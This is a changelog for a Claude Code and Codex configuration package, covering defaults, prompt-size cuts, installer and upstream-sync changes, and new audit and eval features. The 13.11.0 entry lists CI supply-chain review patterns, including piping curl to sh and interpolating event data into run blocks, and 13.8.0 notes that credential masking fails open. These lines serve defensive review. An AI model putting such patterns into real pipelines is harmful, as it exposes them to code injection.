  (`.cc-settings-hooks-fingerprint`), drops any cc-settings-managed MCP
  servers the current install no longer ships, and moves aside the source
  repo's `.claude/settings.local.json` (accreted permission approvals) to a
  timestamped `.bak-<ts>` file — then installs the full baseline fresh. Scope
  is config only: login/auth state, conversation history, projects memory,
  and non-cc-settings plugins are never touched. Recoverable via `--rollback`.

## [15.0.0] — 2026-08-26

Context-cost diet: users were draining ~80% of their usage allowance in a couple
of hours. This release lowers the standing defaults that multiplied token spend
and shrinks the always-injected surfaces; depth stays available per session.

**Default behavior (breaking for anyone relying on the old defaults):**

- `CLAUDE_CODE_EFFORT_LEVEL` default `high` → `medium`. Thinking tokens are
  output-priced and every inheriting subagent spends them; raise per session
  with `/effort high|xhigh`. `planner` and `security-reviewer` now pin `xhigh`
  in frontmatter.
- `CC_PARALLELMAX_THRESHOLD` default 12 → 20 (config and the `tool-cadence`
  code default) — each delegation re-pays a full system prompt.
- Codex cross-model review batched: one review per PR / `/ship` / risky commit
  instead of every diff-producing turn. The `codex-verify` hook now injects
  `[codex:batched]`; `codex exec` bulk routing is unchanged.
- Context guidance: treat 200K tokens as the working ceiling even on 1M-window
  models — input past 200K bills at the long-context premium. Compact or
  `/handoff` by ~150K. MANUAL.md and first-session tables are now token-based.
- The installer preserves existing scalar env values, so these new defaults do
  **not** reach existing installs on upgrade — apply them by hand
  (`/config`, or edit `~/.claude/settings.json`) or reinstall fresh.

**Prompt footprint:**

- `CLAUDE-FULL.md` 12,315 → 9,286 bytes with the same policy content.
- Skill selector descriptions 9,913 → 8,673 bytes; `SKILL_DESCRIPTION_BYTE_BUDGET`
  tightened 10,240 → 8,704 (one-way ceiling).
- Rules diet: `rules/` 54.0 KB → 37.6 KB. Reference material moved to
  `docs/performance-reference.md` and `docs/motion-reference.md` (read on
  demand); every enforcement rule and numeric value stays in the rules. A
  single `.tsx` touch now injects ~38 KB of rules instead of ~52 KB, per
  session and per subagent.

**Installer:**

- Claude managed-file manifest advanced to v5 to ship the two new reference
  docs; historical manifest versions exclude them so ownership and upgrade
  pruning stay accurate.

## [14.0.0] — 2026-08-24

This major release changes the installed instruction surface and Claude managed-file ownership.

**Prompt footprint:**

- Compressed the always-on `AGENTS.md` surface from 26,445 to 15,938 bytes,
  `CLAUDE-FULL.md` from 26,429 to 12,315 bytes, and the Darkroom output style from 5,698 to
  3,375 bytes while preserving their guardrails.
- Compressed skill selector descriptions from 12,230 to 9,937 bytes and agent selector
  descriptions from 6,398 to 4,858 bytes. New byte ceilings prevent those surfaces from drifting
  upward unnoticed.

**Installer:**

- Advanced the Claude managed-file manifest to v4. New installs no longer copy
  `rules/README.md`, removing 1,475 installed bytes, and v3 installs upgrade without leaving the
  previously managed file behind.

**Portability:**

- Made Bun subprocess and test helpers portable to Windows, and isolated FIFO coverage to POSIX
  platforms where named pipes are available.

**Docs:**

- **Full documentation drift audit** — read every reader-facing doc in the repo in full
  (MANUAL.md, README.md, AGENTS.md, CLAUDE.md, CLAUDE-FULL.md, SECURITY.md, all of `rules/`,
  `agents/`, and `docs/`) and cross-checked every factual claim against the actual code, via
  six parallel read-only audits. 46 findings reported (2 were the same cross-file issue caught
  twice); applied across 22 files this pass. Highlights: `triage` was missing from MANUAL.md's
  "All Skills" table despite being a real, managed skill; `docs/frontmatter-reference.md` had
  drifted hardest — stale agent tool lists (phantom `TodoWrite`, missing `SendMessage`), a
  fabricated `context: inherit` value that's never actually valid, and every skill's
  argument-hint/allowed-tools cells out of sync with their `SKILL.md` frontmatter; two docs
  (`docs/settings-reference.md`, `docs/agent-models.md`) and the upstream manifest still
  described a `CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH` pin removed in v13.2.1;
  the settings merge design read as an open proposal when part of it shipped
  (v13.1.0) and the rest was explicitly declined — now marked historical; `docs/security-reference.md`
  had a duplicated OWASP category number (two sections both claimed A07:2021, A04:2021 Insecure
  Design was missing); `agents/maestro.md`'s delegation matrix was missing `deslopper`,
  `security-reviewer`, and `codex-verifier` despite MANUAL.md claiming it delegates to "all of the
  above"; `agents/planner.md` pointed readers to an ADR template that existed nowhere in the repo —
  it now contains one. Also rewrote MANUAL.md's eight-mode `/audit` section from one 900-word
  paragraph into a scannable per-mode list, and split two other dense paragraphs
  (SECURITY.md's auto-update controls, docs/codex-bridge.md's quota-steering mechanics) into
  bulleted lists — same facts, readable without prior context. Full file list in the diff; two
  batches of the sweep declined to report and had to be re-prompted (docs-audit-rules,
  docs-audit-batch-a) — noted here in case the pattern recurs.

## [13.16.0] — 2026-08-20

Sync with Claude Code v2.1.235–v2.1.237 (from v2.1.234). Three upstream releases, mostly bug
fixes; two config-surface additions and two documented behaviors.

**Adopted:**

- **`spellcheck` settings key** (upstream 2.1.235) — underlines misspelled words in the prompt
  input via installed `aspell`/`hunspell`/`ispell`. Added to `src/schemas/settings.ts` as a
  `boolean | object` superset (upstream hasn't pinned the value shape) and documented in
  `docs/settings-reference.md`. Not enabled in `config/` — keeps the strict schema from rejecting
  a live settings.json that sets it.
- **`ANTHROPIC_DEFAULT_MODEL` env var** (upstream 2.1.236) — the model new sessions start on; a
  `/model` pick still overrides it and persists, unlike `ANTHROPIC_MODEL`. Tracked in the manifest
  and the docs env table. cc-settings keeps pinning the default via the `model` settings key.

**Docs:**

- **`notify_when_idle` on cross-session `SendMessage`** (upstream 2.1.236) — one-shot idle notice
  from a same-machine session, replacing `ListAgents` polling. Documented in
  `docs/settings-reference.md` → Cross-session messaging.
- **Built-in "Concise" output style** (upstream 2.1.237) — noted in `MANUAL.md`; Darkroom stays
  the shipped default because Concise targets brevity only, without the register rules.

**Files changed:**

- src/schemas/settings.ts
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- MANUAL.md
- src/setup.ts
- CHANGELOG.md

## [13.15.0] — 2026-08-20

**cc-settings now installs a native Codex harness from the same installer and source tree as Claude
Code.** Native setup replaces `/import` as the recommended path. `/import` remains available for
migrating an existing hand-tuned Claude Code profile.

**Added:**

- **Target selection across the full lifecycle.** `--target=auto|claude|codex|both` now applies to
  install, dry run, status, rollback, and uninstall. `auto` selects both products when `codex` is on
  `PATH`, and Claude Code only otherwise. Unknown flags and invalid values fail closed.
- **A native Codex install package.** Full installs manage a marked `AGENTS.md` block, Codex role
  TOMLs, `rules/darkroom.rules`, allowlisted runtime source, a version sentinel, Codex-specific
  backups, and the `darkroom@cc-settings` plugin. The plugin supplies the 38 shared skills, the fixed
  HTTPS Figma MCP, compatible lifecycle hooks, and Codex UI metadata. User-created and ignored
  checkout files are not copied into the managed runtime.
- **Ownership-aware Codex lifecycle operations.** Reinstalls preserve unrelated agents, rules, and
  instruction text. First installs refuse same-name collisions. Light switches, rollback, and
  uninstall remove only sentinel-owned native agent files, while uninstall keeps backups.

**Changed:**

- **Codex setup documentation now leads with the native installer.** It documents one-time hook
  trust review through `/hooks`, MCP authentication, the Codex-specific light profile, independent
  product backups, IDE plugin limits, and Claude-only workflow boundaries.
- **Codex MCP defaults now avoid mutable registry commands.** Context7 and Chrome DevTools are not
  auto-run from unpinned packages. Users may configure reviewed and pinned versions. Shared Codex
  workflows fall back from the unbundled `tldr` server to `rg` and native search.
- **The bootstrap flag reference now covers Codex targets and uninstall.** The remote one-liners
  still run the default target; passing flags requires running the bootstrap from a checkout.


**`/audit` reshuffled: Maintainability and Codebase modes merged into one, new empirical-only Performance mode.** The two modes fanned the same whole-repo readers over the same files and shipped near-identical reports, so they now run as one Codebase mode with two hunt lists — a structure lens (should this code exist? — the Cursor thermo-nuclear rubric + context7 dependency audit) and a behavior lens (does it do what it promises? — the fable-audit adversarial categories). The mode router's maintainability-vs-correctness clarifying question is gone; bare "audit the codebase" routes straight in. The new **Performance mode** covers client runtime, bundle/build, server/data, and code-level hot paths with a hard evidence rule: a finding does not exist until a measurement confirms it — static reading only generates hypotheses, each confirmed or discarded by a profile/benchmark/timed run, unmeasurable leads quarantined in an ungraded appendix, and a "not measurable" repo gets a stop, not a speculative report. Severity anchors on budgets (CWV good thresholds, per-route first-load JS) where a limit is named and on leverage (measured cost × path frequency) otherwise. Client-runtime numbers delegate to the same Lighthouse protocol `/lighthouse` uses; `/lighthouse` keeps the single-page fix-until-targets loop and dropped the ambiguous "performance audit" trigger. Mode count stays eight; skill count unchanged. Updated: `skills/audit/SKILL.md`, `skills/audit/references/audit-contract.md`, `skills/audit/references/nuclear-review.workflow.js` (header), `skills/lighthouse/SKILL.md` (description), `MANUAL.md`.

**Also in this release:** audit's codebase mode reconciles `SHORTCUT:` markers like documented decisions and adds `deslop-cli` as a second advisory dead-code signal; the performance mode's hypothesis sweep targets high fan-in hubs from the tldr call graph; findings hand off by type (dead code/duplication → `deslopper`, structure → `/zero-tech-debt`/`/refactor`, client runtime → `/lighthouse`); `oracle` and `strategist` cross-reference each other to resolve their trigger adjacency; the Codex native install's collision error now names its remediation.

## [13.14.0] — 2026-08-18

**The audit skill gains an SEO mode — discoverability for search engines and answer engines.** Distilled from shipped Darkroom work: satus PRs #348/#405/#413 and darkroomengineering/website PRs #40/#65 independently converged on one discoverability architecture, and the mode encodes that destination shape as 17 mechanical checks so any client project can be audited against it.

**Added:**

- **`skills/audit/references/seo-checks.md`** — the check reference (S1–S17, stable IDs), five groups: canonical integrity (self-referential per route; Next.js replaces, never merges, a child's `alternates`), advertised-vs-rendered (every sitemap URL must 200 — the sitemap never checks reachability itself), per-content metadata, structured data (JSON-LD hygiene, no fabricated facts), and AEO surfaces (`/llms.txt` generated from shared sources, AI crawlers named in robots.txt, machine-view routes for canvas-heavy sites). Each check carries the curl/grep detection command and the fix's destination shape.
- **`Mode: SEO` in `skills/audit/SKILL.md`** — rides the Shared Contract (CONFIRMED/PLAUSIBLE, stable IDs, `docs/audits/seo-audit-YYYY-MM-DD.md`), runs mechanical checks before source reading, and adds a per-check verdict table so successive audits diff against the last run. Router triggers: "seo audit", "aeo", "ai engine optimization", "answer engine", "rank better".

**Changed:**

- The audit skill description was compressed to fit the new mode under the 1024-char per-skill cap and the 12 KiB index budget — trigger phrases dropped where the remaining description text already carries the routing keyword ("harsh maintainability review", "docs audit", "audit the workflows", "abuse paths", "discoverability audit", "llms.txt").

## [13.13.0] — 2026-08-18

**Sync with Claude Code v2.1.234** (from 2.1.228; 2.1.230 was never published — the upstream changelog jumps 2.1.229 → 2.1.231). The headline is upstream removing the todo/task tools from Opus 4.8+ models; cc-settings follows the removal instead of opting back in.

**Adopted:**

- **Todo/task tools stripped from agent frontmatter** (upstream 2.1.233 removed `TodoWrite` and `TaskCreate/Get/Update/List` on Opus 4.8+, Sonnet 5, Fable 5, Mythos 5). `implementer` loses `TodoWrite`; `deslopper` loses the `Task*` quartet; `maestro` loses both, and its teams-orchestration and batch-detection prose no longer leans on a shared task list. The alternative — `CLAUDE_CODE_ENABLE_TODO_TOOLS=1` in `config/10-core.json` — was considered and rejected at the sync gate: follow the upstream direction rather than pin old behavior. Why this matters: with the session on Opus 5 and subagents on Sonnet 5, all three agents were declaring tools that no longer exist.
- **`sandbox.ripgrep`** (2.1.232) in `src/schemas/settings.ts` — third sandbox binary override next to `bwrapPath`/`socatPath`; honored only from user/managed/`--settings` scopes, and managed overrides of any of the three now require approval.
- **Marketplace keys** (2.1.232) in `src/schemas/settings.ts` — `additionalMarketplaces` and `allowedMarketplaces`, the new friendlier aliases for `extraKnownMarketplaces`/`strictKnownMarketplaces`, plus `extraKnownMarketplaces` itself, which predates this window but was never modelled.
- **Seven env vars** in the manifest and `docs/settings-reference.md`: `CLAUDE_CODE_TOOL_MEMORY_LIMIT`, `CLAUDE_CODE_WEBFETCH_CACHE_TTL_MS`, `CLAUDE_CODE_ENABLE_TODO_TOOLS` (2.1.233); `CLAUDE_CODE_PROJECT_DIR_NAME`, `CLAUDE_CODE_GOAL_CHECKIN_MINUTES` (2.1.234); `CLAUDE_CODE_WORKFLOW_PREFIX_STAGGER_MS`, `CLAUDE_CODE_ATTRIBUTION_HEADER` (2.1.229).
- **Docs:** `CLAUDE-FULL.md` cross-session messaging paragraph gains the 2.1.232 upgrades (bare-name `SendMessage` delivery, `@`-mention of sessions, unique live-session names).

**Deletions / Native-now-redundant:** none. Checked and cleared: the removed "Default teammate model" `/config` row (zero references here), the native GitLab MR statusline badge (custom `statusline.ts` unaffected), and the new `/config` rows for dialog expiry and cross-session inbound (keys modelled since the 2.1.224 sync).

**Skipped:** all GitLab integration, gateway/enterprise surfaces, plugin marketplace `command` sources (no plugin-source schema here — same call as the 2.1.224 sync), the `selection:clear` keybinding, and the usage-limit auto-continue toggle (its settings key is unnamed upstream; the loose root tolerates it).

**Files changed:**
- agents/implementer.md
- agents/deslopper.md
- agents/maestro.md
- src/schemas/settings.ts
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- CLAUDE-FULL.md
- CHANGELOG.md
- package.json
- src/setup.ts
- .claude-plugin/plugin.json
- .codex-plugin/plugin.json

## [13.12.0] — 2026-08-13

**Codex gets a distribution surface — one source tree, two harnesses.** cc-settings already pairs with Codex at runtime through the bridge (`docs/codex-bridge.md`); this adds the *setup* half, so a Codex user can consume the same standards and skills without a fork or a second installer.

**Added:**

- **`.codex-plugin/plugin.json`** — a Codex-native plugin manifest that points at the shared `./skills/` directory rather than copying it. Both marketplaces now advertise the same `darkroom` plugin from the same checkout, so the skill library cannot drift between them.
- **`docs/codex.md`** — the setup doc. Recommends Codex's native `/import` of an installed Claude Code harness as the complete path (it translates instructions, settings, skills, hooks, MCP servers, and subagents), and documents the plugin manifest as a skills-only preview for packaging validation and incremental porting. Records the distribution decision: keep Codex support in this repo; do not create a `codex-settings` repository unless Codex needs independently versioned behavior.
- **Version-sync coverage for the new manifest** in `tests/plugin-manifest.test.ts` — the version-bearing file count goes from three to four, and a new identity-alignment test pins `name`, `author`, `repository`, and `license` equal across both plugin manifests. Without it the two manifests could describe different plugins under one marketplace entry.

**Changed:**

- **`README.md`** — the one-line description now says "AI coding configuration" instead of "Claude Code configuration", since the Claude harness is no longer the only consumer. Adds a Codex setup pointer and a `docs/codex.md` row to the docs table.

**Boundary worth knowing:** the plugin path exposes `SKILL.md` files only. `CLAUDE-FULL.md`, Claude settings, hooks, and role-agent definitions still need the import's translation, and several orchestrated skills refer to Claude role-agent conventions. Do not call the skill library Codex-native until representative multi-agent, review, and shipping flows pass there.

**Files changed:**
- .codex-plugin/plugin.json (new)
- docs/codex.md (new)
- docs/codex-bridge.md
- README.md
- CHANGELOG.md
- package.json
- src/setup.ts
- .claude-plugin/plugin.json
- tests/plugin-manifest.test.ts

## [13.11.0] — 2026-08-12

**Security-review techniques folded in from [vercel-labs/deepsec](https://github.com/vercel-labs/deepsec) (Apache-2.0); no new skill, 38-skill ratchet holds.** deepsec is a standalone paid AI vulnerability scanner — its product code isn't portable, but its investigation prompt and matcher library carry concrete review heuristics cc-settings lacked.

**Adopted:**

- **`agents/security-reviewer.md` gains an Auth-Review Discipline section** — three rules from deepsec's investigation prompt: only middleware that wraps the handler directly counts as an auth check (edge/proxy/CDN/WAF and Next.js `middleware.ts` are explicitly insufficient); a four-surface auth-bypass checklist (URL manipulation, auth-flow tampering, resource-level authorization gaps, and negated permission checks like `!(await auth.can(...))` with inverted logic); and a static-analysis-only constraint (never reproduce or exploit, review source only).
- **`docs/security-reference.md` gains Framework Auth & Supply-Chain Checklists** — from deepsec's tested matcher library: every export from a `'use server'` file is a publicly callable POST endpoint regardless of client call sites (and auth *present* is not auth *correct* — the call's logic still gets reviewed), untrusted `searchParams`/dynamic segments, cross-tenant `unstable_cache` keys; a GitHub Actions checklist (`pull_request_target` with PR checkout, unpinned action refs, `${{ github.event.* }}` interpolated into `run:` blocks, `permissions: write-all`, `curl | sh`); and a compact Dockerfile/Terraform checklist (digest-pinned `FROM`, non-root `USER`, IAM wildcards, `0.0.0.0/0` ingress, SHA-pinned modules).
- **`docs/security-reference.md` gains "Wiring a Security Scanner into PR CI"** — the two-job pattern with its threat model kept intact: the analyze job runs PR code with read-only permissions (a PR controls its own postinstall scripts and CLI-loaded config, which run before your steps), the comment job holds `pull-requests: write` and never executes PR code; net-new-findings-only gating (baseline read from the base ref, never the PR checkout) so pre-existing debt doesn't turn every touching PR red; a same-repo gate on the secret-bearing job (deepsec's doc calls it an `author_association` gate in one section and UX cleanup in another — the same-repo check is what its shipped workflow implements, and it's what keeps scanner credentials from being reachable by fork PR code), optional label-gating for defense-in-depth; SHA-pinned actions and three-dot merge-base diffs.
- **`/audit` threat-model mode gains a fifth hunt category** — the repo's own delivery pipeline as an entry point, walking the new checklists.

**Explicitly not taken:** deepsec's runbook SKILL.md (drives their paid CLI), the scanner itself (different tier — at most a companion tool), and the generate-validate-explosion-check contract for LLM-authored regex (genuinely novel, but cc-settings has no LLM-generated-pattern feature to guard yet — parked as a reference design in this entry).

**Files changed:**
- agents/security-reviewer.md
- docs/security-reference.md
- skills/audit/SKILL.md
- src/setup.ts
- .claude-plugin/plugin.json
- package.json
- CHANGELOG.md

## [13.10.1] — 2026-08-12

**Sync with Claude Code 2.1.228, plus a schema repair from 2.1.226.** The 2.1.227 and 2.1.228 changelogs are entirely bug fixes and UI polish — no new settings keys, hook events, env vars, tools, or agent-frontmatter fields, so nothing to adopt and nothing to dedupe.

**Adopted:** nothing from 2.1.227–2.1.228 itself. One repair from the previous release: `remoteControlAtStartup` (v2.1.226) was enabled in `config/10-core.json` without a matching key in the settings schema, failing the composed-fragments known-key test — now in `src/schemas/settings.ts`, the manifest's `knownSettingsKeys`, the regenerated `schemas/settings.schema.json`, and the settings-reference table.

**Deletions / Native-now-redundant:** nothing. Two candidates were checked and cleared: the 2.1.228 Write-tool change (newer models may overwrite unread files) doesn't touch `CLAUDE-FULL.md`'s Edit Strategy, which is about Edit-tool exact-match failures; the cross-session messaging fixes don't change the semantics `docs/settings-reference.md` documents. The memory-folder cleanup fix and the marketplace settings-merge fix benefit installs silently.

**Files changed:**
- upstream/claude-code-manifest.json
- src/setup.ts
- src/schemas/settings.ts
- schemas/settings.schema.json
- docs/settings-reference.md
- .claude-plugin/plugin.json
- package.json
- CHANGELOG.md

## [13.10.0] — 2026-08-11

**Two external skill repos folded in; the 38-skill ratchet held.** A research pass over [openai/skills](https://github.com/openai/skills) (32 curated skills) and [emilkowalski/skills](https://github.com/emilkowalski/skills) (10 skills) found six things worth taking. None became a new skill — everything grafted into existing skills and rules, which is exactly the consolidation pressure the ratchet exists to apply.

**From openai/skills (each skill individually licensed; both sources verified Apache-2.0):**

- **`plan-feature` gains a Goal Quality Bar** — a gate *before* the discovery interview, adapted from `define-goal`. The old Phase 1 asked three soft questions (problem/who/success) with no rejection discipline, so "make progress on X" sailed through to a PRD. The gate demands what's true when done, the evidence, the threshold, the scope bound, and the stop condition; rejects pure activity goals until sharpened; and carries a domain-keyed validator table (bug → failing-then-passing repro, perf → metric+threshold+method+runs, research → the decision it unblocks). When a clean one-liner falls out, the interview is skipped entirely — the gate is also an off-ramp.
- **`/audit` gains a Threat-Model mode** — the one clean capability gap in the security surface: `security-reviewer` is diff-scoped and nothing produced a standing threat-model document. Repo-grounded STRIDE-style workflow: trust boundaries and assets, attacker capabilities *with explicit non-capabilities* (an uncalibrated attacker inflates every finding downstream), abuse paths tied to attacker goals, likelihood×impact with the reasoning written out, mitigations mapped one-to-one to components. Pauses to ask about deployment/exposure/sensitivity before finalizing, because those answers reshape severity.
- **`/review`'s PR-comments variant follows through** — it summarized reviewer feedback but stopped there. It now runs a triage → approval gate → fix → push → thread-reply loop. Cross-model review caught two real bugs in the first draft: `gh pr comment` posts issue-level comments that never attach to a review thread (replies now go through the REST replies endpoint, and resolution is explicitly left to the reviewer), and "re-run the digest until Blocking hits zero" was unachievable since comments don't disappear when fixed — the digest now tracks addressed-vs-open with commit SHAs.

**From emilkowalski/skills (MIT) — the animation-taste layer cc-settings never had.** The repo had no easing curves, no duration budgets, and no framework for whether something should animate at all; for a studio whose work is motion-heavy that was the largest documented gap this release closes:

- **`/qa` gains a Motion Opportunities pass** (from `find-animation-opportunities`) — finds places that *should* animate and rejects everywhere that shouldn't. Every candidate survives a four-question gate: frequency (100+/day → never animate, no exceptions), a named purpose ("it looks cool" is not on the list), the duration budget, and function (decorative motion hurts data the user is reading). Output is capped at 5–7 suggestions pulling values from the project's own tokens, and **must** include 2–5 rejected candidates tagged with the question that killed them — the rejection list is what separates the pass from a wishlist. The qa fork's tool list gained `Read`/`Grep`/`Glob`; cross-model review caught that the pass instructed greps the fork couldn't execute.
- **`/review` gains an animation checklist** (from `review-animations`) — ten standards enforced per-diff when motion code is touched (justified motion, frequency-appropriateness, `ease-in` as a hard block, sub-300ms with modals/drawers sanctioned to 500ms, trigger-anchored `transform-origin`, interruptibility, GPU-only properties, reduced-motion, asymmetric enter/exit, cohesion), plus flag-on-sight escalation triggers and a remedial order that starts with "delete the animation".
- **`/audit` gains a Motion mode** (from `improve-animations`) — whole-repo animation audit producing self-contained implementation plans, slotting into the same mode-router skeleton as the other six. Seven modes total.
- **`rules/ui-skills.md` Animation Constraints rewritten** — the three old bullets become easing tokens (`--ease-out`, `--ease-in-out`, `--ease-drawer` with cubic-bezier values), a duration budget by element type, the should-it-animate frequency table, and a never-ship list. One deliberate policy change: **"only animate when explicitly requested by design" is gone** — the gate replaces it, and `/qa` now proposes motion rather than waiting for design to ask. Also new: a curated library-picks table (cmdk, NumberFlow, dnd kit, Virtuoso, the clsx/cva split).
- **`rules/motion-physics.md` is new** (rules are uncapped) — interruptibility as the first law of gesture-driven motion, 1:1 direct manipulation with pointer capture *and* `touch-action`/`pointercancel` handling, Apple-style spring defaults (`duration`+`bounce`, bounce only when the gesture carried momentum), velocity handoff at release, momentum projection, rubber-banding, asymmetric timing, clip-path recipes, a debugging-feel method, and a vocabulary table for briefing agents precisely.

**Adjudicated cross-model review, both rounds.** Codex returned 4 findings on the openai batch and 8 on the motion batch; all 12 verified against the files before acting, all 12 confirmed and fixed pre-land — including three internal contradictions (reduced-motion "gentler not zero" vs an old example that zeroed durations; the 300ms rule vs the 500ms modal allowance stated without a carve-out; clip-path counted as both "third" and "fourth" sanctioned property).

**Explicitly not taken:** Stagehand (the repo has zero Playwright to replace, and its LLM-picks-the-selector layer duplicates what Claude already does through chrome-devtools MCP — at added cost and nondeterminism); openai's deploy/Notion/Linear/Codex-specific skills; `ask-sonner`; `emil-design-eng` (90% internal duplicate). Emil's `prototype` (N divergent UI variants behind a live picker) is genuinely novel but skill-shaped — taking it means retiring one of the 38, a REPLACE decision deliberately left open.

## [13.9.0] — 2026-08-10

**Agent teams are now enabled, and deliberately not the default.** `CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS: "1"` ships in `config/10-core.json`. Until now it was set nowhere, while three separate files described team workflows — so no team had ever formed from our config.

Enabling the flag makes teams *available*, not automatic. Claude still forms one only when asked, or when it proposes one and you approve.

**The rule that keeps them from becoming the default** (`CLAUDE-FULL.md` → "Agent teams — enabled, deliberately not the default"): parallelism is *not* the criterion, because subagent fan-out is already parallel and already gives each worker its own context window. The one thing teams do that subagents cannot is let workers talk to each other — shared task list, direct messaging — where a subagent only reports back. So the test is:

> Does worker A need to see, challenge, or build on what worker B found *while both are still working*?

Yes → team (competing hypotheses that should disprove each other, a review whose lenses need to argue). No → parallel `Agent` calls, which are cheaper and land results in one place instead of N transcripts. Tokens are a real input but not the deciding one; trading them for wall-clock is often right. Spend them when the debate is the point.

**Four feasibility gates that come before cost**, all from upstream's documented limitations: teammate permission prompts surface in the **lead**, so a team is not an unattended mechanism; `/resume` and `/rewind` do not restore in-process teammates; teammates cannot spawn teammates, so `maestro` running as a teammate cannot fan out; and two teammates editing one file overwrite each other — split by file ownership at spawn, since teammates are separate sessions and cannot take the `worktree` isolation flag a subagent can.

**Files changed:**

- `config/10-core.json` — the flag. New template env keys reach existing installs through `settings-merge.ts`'s `{ ...team, ...user }`, so a `setup.sh` re-run picks it up.
- `CLAUDE-FULL.md` — the selection rule, plus a routing-table row for "workers must argue with each other, not just report back".
- `skills/orchestrate/SKILL.md` — corrects the prerequisites text written earlier the same day, which said cc-settings does not enable teams.
- `docs/settings-reference.md` — env-table row for the flag.

## [13.8.0] — 2026-08-10

**Sync with Claude Code v2.1.226.** Both features in this window ship real config that the changelog doesn't mention, so the shapes here were read out of the 2.1.226 binary and cross-checked against the cross-session-messaging docs page rather than inferred from release notes.

**Adopted — cross-session messaging (upstream 2.1.224):**

- `crossSessionInbound` (`"accept" | "hold" | "refuse"`) in `src/schemas/settings.ts` — what a session does with messages arriving from your other sessions. The trap worth knowing: **unset is not `accept`**. With no value in scope Claude Code decides per message by comparing both sessions' permission modes, and holds anything a `bypassPermissions` session sends. A `"refuse"` in *project or local* settings outranks every other scope, inverting the usual precedence.
- `isolatePeerMachines` (boolean) — approval gate before a message leaves the machine. `true` from any scope wins, so a checked-in project file can turn it on but never off.
- `dialogExpiry` (`"60s" | "5m" | "10m" | "never"`, default `"5m"`) — how long a held-message approval dialog waits. Typed from the binary's own enum; the docs describe it in prose as "five minutes", which reads as a duration in milliseconds and is not.
- `sandbox.network.allowUnixSockets` / `allowAllUnixSockets` — predate this window but were never modelled. They decide whether a *sandboxed* Bash command can reach a session's inbox socket, which makes them load-bearing for this feature.
- Manifest: `CLAUDE_CODE_MESSAGING_SOCKET` added to `knownEnvVars`, `ListAgents` to `knownBuiltinTools`.
- `CLAUDE-FULL.md` "Resume, don't respawn" said `SendMessage` resumes agents you spawned; it now also reaches your other sessions, and the rule said nothing about that.

**Adopted — sandbox credential masking (upstream 2.1.224):**

- `decode: "jwt"` and `maskClaims` on both `credentials.files` and `credentials.envVars` entries. A JWT-shaped secret is replaced with a *synthetic* JWT rather than an opaque sentinel, so tools that parse the token structurally keep working; `maskClaims` narrows that to named claims. **Both fail open** — a value that doesn't verify as a JWT is left readable inside the sandbox with only a console warning, which is worth knowing before trusting either as protection.
- `credentials.awsPairs` and `credentials.sigv4` (`streaming`/`presigned`/`sigv4a`, each `"deny"` by default). SigV4 signs requests with the secret itself, so a masked AWS secret produces a signature the service rejects; declaring the pair lets the proxy re-sign on egress.
- These four were already in the **2.1.223** binary — 2.1.224 added validation and diagnostics, not the surface. So this closed a pre-existing gap the changelog happened to surface, not fresh drift. Nothing had been silently stripped, because the nested sandbox objects went loose in the previous sync.

**Corrected:**

- `CLAUDE_CODE_MAX_SUBAGENTS_PER_SESSION` was documented as "default 200". Upstream removed that cap in 2.1.224; the variable is still recognized, so the row now says to set it explicitly if you want a ceiling.

**Skipped, with reasons:** `claude self-hosted-runner` and its ~30 `CLAUDE_RUNNER_*` env vars (Team/Enterprise, injected *by* the runner rather than user-set); the `archive` plugin source (lives in `known_marketplaces.json` — cc-settings models marketplace IDs only, so there's no plugin-source schema to extend); the gateway spend-limit message; the `claude agents` workspace-trust prompt. 2.1.226 was bug-fixes-only.

**Known gap, not fixed here:** the binary's settings enumeration carries ~70 top-level keys `knownSettingsKeys` doesn't have (`theme`, `verbose`, `autoCompactEnabled`, `askUserQuestionTimeout`, `daemonColdStart`, the `totalTokensReminder*` and `ssh*` families, …). Nearly all long predate this window, so folding them into a version-sync diff would have buried the actual drift. Recorded in the manifest notes; it needs its own reconciliation pass.

**Files changed:**

- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `CLAUDE-FULL.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [13.7.0] — 2026-08-07

**`/autoresearch` was scoring a contaminated environment.** It sampled skill variants by spawning `Agent(implementer, …)` — an in-process subagent, which inherits `~/.claude/CLAUDE.md`, the installed hooks, and the whole skill list. Every measurement was therefore *our config plus the skill*, never the skill. When the skill under test overlapped anything already in CLAUDE.md (delegation, register, the Laziness Ladder), the loop optimized toward a baseline that already contained the behavior it was trying to add, and a genuine improvement scored as worthless.

Samples now run as an isolated subprocess with settings disabled and the model pinned:

```bash
claude -p --setting-sources "" --strict-mcp-config \
  --model "$AUTORESEARCH_MODEL" --append-system-prompt "$BODY" "<test input>"
```

`--setting-sources ""` loads none of `user`/`project`/`local`. The model pin matters for the same reason: isolation also drops the operator's saved model and effort settings, so an unpinned run silently measures whatever the CLI currently defaults to — the score then drifts between machines and across releases. The pinned model is now part of the recorded result, configurable via `model:` in RESEARCH.md (default `claude-sonnet-5`).

Two more holes closed in the same loop. **Guardrails**: the checklist measured whether a skill did its job but never noticed a mutation buying a higher score by cutting something that mattered — a terser variant that drops a confirmation step scores *better* on a concision-shaped checklist. The judge now also scores correctness and safety 1–5 plus a blocker flag, and a KEEP requires no blocker, both guardrails within 0.1 of their baseline, *and* the usual checklist improvement. A round that trips a guardrail logs as `vetoed`, not `reverted` — it found a real exploit in the metric and should never be re-proposed. **Control arm**: mutation scores are relative and say only that variant B beat variant A, never that the skill beats no skill. Publishing any "this skill helps" claim now requires an extra condition carrying a plain one-line instruction of the same intent; skill-vs-instruction is the honest delta, skill-vs-empty conflates the skill with the generic ask.

Rubric shape adapted from [ayghri/i-have-adhd](https://github.com/ayghri/i-have-adhd)'s eval harness (MIT); the control-arm design from [juliusbrussee/caveman](https://github.com/JuliusBrussee/caveman)'s, whose earlier version made exactly the skill-vs-nothing mistake and published inflated numbers because of it.

**`SHORTCUT:` markers give the Laziness Ladder a receipt.** The ladder told you to cut corners and nothing tracked the ones you cut deliberately. A deliberate simplification with a known ceiling now carries a comment naming both the ceiling and what should trigger revisiting it:

```ts
// SHORTCUT: single global lock, not per-key.
// ceiling: contention above ~50 rps
// upgrade: shard by key hash when p99 write latency climbs
```

